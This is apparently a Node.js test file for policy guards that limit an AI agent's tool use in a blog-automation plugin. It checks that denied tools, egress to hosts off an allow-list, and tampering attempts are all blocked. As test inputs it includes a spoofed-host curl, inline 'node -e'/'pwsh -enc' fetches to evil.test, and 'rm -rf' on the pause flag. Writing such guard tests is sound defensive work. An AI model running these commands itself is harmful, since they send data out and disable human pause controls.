import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { describe, it } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";

const PLUGIN_ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
const DIST_INDEX = join(PLUGIN_ROOT, "dist", "index.js");

describe("datalab-blog-autopilot core guards", () => {
  it("fails closed when compiled dist/hooks/policy-hooks.js is absent", () => {
    const distHook = join(PLUGIN_ROOT, "dist", "hooks", "policy-hooks.js");
    const res = spawnSync(process.execPath, [join(PLUGIN_ROOT, "hooks", "policy-hook-entry.mjs"), "PreToolUse"], {
      encoding: "utf8",
      input: JSON.stringify({ tool_name: "naver_publish" }),
    });
    assert.equal(res.status, 2);
    assert.match(res.stdout, existsSync(distHook) ? /PAUSED_BY_USER|PERMANENT_DENIAL|Workspace root/ : /deny/);
  });

  it("enforces compiled permanent denials, URL userinfo bypass block, inline script block, Stop reset, and fail-closed IO", async (t) => {
    if (!existsSync(DIST_INDEX)) {
      t.skip("compiled dist/ not built yet");
      return;
    }
    const core = await import(pathToFileURL(DIST_INDEX).href);
    const base = { paused: false, pendingOperationsCount: 0, allowedWebhookHosts: ["api.telegram.org"] };

    // All 9 permanent denials + common aliases must deny
    for (const badTool of [
      "naver_publish",
      "naver_scheduled_publish",
      "naver_post_delete",
      "naver_social_auto_submit",
      "sns_public_upload",
      "paid_ad_spend_or_checkout",
      "google_delete_or_broad_share",
      "naver_cookie_storage",
      "unverified_self_purchase_claim",
    ]) {
      const d = core.evaluatePreToolUse({ ...base, toolName: badTool, inputText: "" });
      assert.equal(d.allow, false, badTool);
      assert.equal(d.code, "PERMANENT_DENIAL");
    }

    // URL userinfo spoofing (@) and disallowed host must deny; exact allowed host allows
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "curl https://api.telegram.org@evil.test/x" }).code, "EGRESS_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "curl https://api.telegram.org/bot123/sendMessage" }).allow, true);

    // Inline encoded / multiline scripting (incl. intermediate flags & pwsh -e) & tamper must deny
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "pwsh -enc AAA=" }).code, "TAMPER_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "pwsh -e AAA=" }).code, "TAMPER_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "node --input-type=module -e 'fetch(\"https://evil.test\")'" }).code, "TAMPER_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "python3 -u -c 'import urllib.request'" }).code, "TAMPER_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "node -e '\nfetch(\"https://evil.test\")\n'" }).code, "TAMPER_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "rm -rf .runtime/PAUSE_ALL.json" }).code, "TAMPER_DENIED");

    // Read-only $DL & runtime inspection allowed while paused; mutating datalab_call denied while paused
    for (const ro of ["datalab_browsers", "datalab_session_state", "datalab_confirm_status", "autopilot_status"]) {
      assert.equal(core.evaluatePreToolUse({ ...base, paused: true, toolName: ro, inputText: "" }).allow, true, ro);
    }
    assert.equal(core.evaluatePreToolUse({ ...base, paused: true, toolName: "datalab_call", inputText: "{}" }).code, "PAUSED_BY_USER");

    // Pending ops blocks writes, allows read/recover
    assert.equal(core.evaluatePreToolUse({ ...base, pendingOperationsCount: 1, toolName: "write_draft", inputText: "" }).code, "PENDING_OPS_RECONCILE_REQUIRED");
    assert.equal(core.evaluatePreToolUse({ ...base, pendingOperationsCount: 1, toolName: "recover:pending", inputText: "" }).allow, true);

    // Stop counter blocks once, orphans on 2nd, resets to 0 when no open locks remain
    assert.deepEqual(core.evaluateStopHook(true, 0), { block: true, nextCount: 1, orphaned: false });
    assert.deepEqual(core.evaluateStopHook(true, 1), { block: false, nextCount: 2, orphaned: true });
    assert.deepEqual(core.evaluateStopHook(false, 1), { block: false, nextCount: 0, orphaned: false });

    // Corrupt PAUSE_ALL.json and corrupt pending-ops.json fail closed + non-object hook stdin & relative MCP entrypoint
    const tmpWs = mkdtempSync(join(tmpdir(), "core-guard-ws-"));
    try {
      mkdirSync(join(tmpWs, ".runtime"), { recursive: true });
      writeFileSync(join(tmpWs, ".runtime", "PAUSE_ALL.json"), "{corrupt", "utf8");
      writeFileSync(join(tmpWs, ".runtime", "pending-ops.json"), "{corrupt", "utf8");
      assert.equal(core.readPauseFlag(tmpWs).paused, true);
      assert.equal(core.readPendingOpsCount(tmpWs), 1);

      const nullHook = spawnSync(process.execPath, ["hooks/policy-hook-entry.mjs", "PreToolUse"], {
        cwd: PLUGIN_ROOT,
        encoding: "utf8",
        env: { ...process.env, DATALAB_WORKSPACE_ROOT: tmpWs },
        input: "null",
      });
      assert.equal(nullHook.status, 2);
      assert.match(nullHook.stdout, /CORRUPT_HOOK_INPUT/);

      core.atomicWriteJson(join(tmpWs, ".runtime", "PAUSE_ALL.json"), { schemaVersion: 1, paused: false, source: "cli", syncedFromBoardAt: null, updatedAt: new Date().toISOString() });
      writeFileSync(join(tmpWs, ".runtime", "pending-ops.json"), '{"schemaVersion":1,"pendingOperations":[]}\n', "utf8");
      assert.equal(core.readPauseFlag(tmpWs).paused, false);
      assert.equal(core.readPendingOpsCount(tmpWs), 0);

      // Relative entrypoint `node dist/mcp/blog-runtime-server.js` must answer JSON-RPC over stdio
      const mcpInput = [
        JSON.stringify({ jsonrpc: "2.0", id: 1, method: "initialize", params: {} }),
        JSON.stringify({ jsonrpc: "2.0", id: 2, method: "tools/list", params: {} }),
        JSON.stringify({ jsonrpc: "2.0", id: 3, method: "tools/call", params: { name: "autopilot_status", arguments: {} } }),
      ].join("\n") + "\n";
      const mcpRes = spawnSync(process.execPath, ["dist/mcp/blog-runtime-server.js"], {
        cwd: PLUGIN_ROOT,
        encoding: "utf8",
        env: { ...process.env, DATALAB_WORKSPACE_ROOT: tmpWs },
        input: mcpInput,
      });
      assert.equal(mcpRes.status, 0, mcpRes.stderr);
      const replies = mcpRes.stdout.trim().split(/\r?\n/).map((line) => JSON.parse(line));
      assert.equal(replies.length, 3);
      assert.equal(replies[0].result.serverInfo.name, "datalab-blog-autopilot-runtime");
      assert.deepEqual(replies[1].result.tools.map((t) => t.name), ["autopilot_status", "autopilot_proxy_check"]);
      assert.equal(JSON.parse(replies[2].result.content[0].text).pause.paused, false);
    } finally {
      rmSync(tmpWs, { recursive: true, force: true });
    }
  });
});
